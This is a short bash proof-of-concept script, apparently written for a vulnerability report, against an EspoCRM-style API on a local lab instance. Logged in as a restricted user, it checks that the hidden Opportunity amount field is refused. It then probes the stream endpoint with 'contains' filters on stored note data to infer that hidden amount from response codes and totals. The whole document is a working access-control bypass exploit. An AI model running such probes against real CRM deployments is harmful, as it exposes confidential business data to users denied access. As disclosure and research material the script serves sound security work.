#!/bin/bash
# Usage: ./poc.sh http://127.0.0.1:9584 <opportunity id>
# Runs as the regular user "ua", whose role hides Opportunity.amount.
B="$1/api/v1"; ID="$2"; U="ua:lab-ua-pw-1A"
get() { curl -s -o /tmp/espo-poc-body -D /tmp/espo-poc-head -w '%{http_code}' -u "$U" "$B/$1"; }
reason() { grep -i '^X-Status-Reason:' /tmp/espo-poc-head | tr -d '\r' | cut -d' ' -f2-; }

echo "== 1. The record itself: amount is not returned to ua"
get "Opportunity/$ID" >/dev/null
python3 -c "import json;d=json.load(open('/tmp/espo-poc-body'));print('  name:',d.get('name'),'| amount present:', 'amount' in d)"

echo "== 2. Control: filtering opportunities on the hidden field is refused"
c=$(get "Opportunity?where%5B0%5D%5Btype%5D=greaterThan&where%5B0%5D%5Battribute%5D=amount&where%5B0%5D%5Bvalue%5D=1")
echo "  HTTP $c  $(reason)"

echo "== 3. Control: the stream returns the update note with the values removed"
get "Opportunity/$ID/stream" >/dev/null
python3 -c "
import json
for n in json.load(open('/tmp/espo-poc-body'))['list']:
    if n['type']=='Update': print('  Update note data:', json.dumps(n.get('data')))"

echo "== 4. Search the stored note data for guesses of the amount"
for v in 73 74 5 6 73000 50000; do
  c=$(get "Opportunity/$ID/stream?where%5B0%5D%5Btype%5D=contains&where%5B0%5D%5Battribute%5D=data&where%5B0%5D%5Bvalue%5D=%22amount%22%3A$v")
  if [ "$c" = 200 ]; then echo "  \"amount\":$v  -> HTTP 200 total=$(python3 -c "import json;print(json.load(open('/tmp/espo-poc-body'))['total'])")"
  else echo "  \"amount\":$v  -> HTTP $c  $(reason)"; fi
done
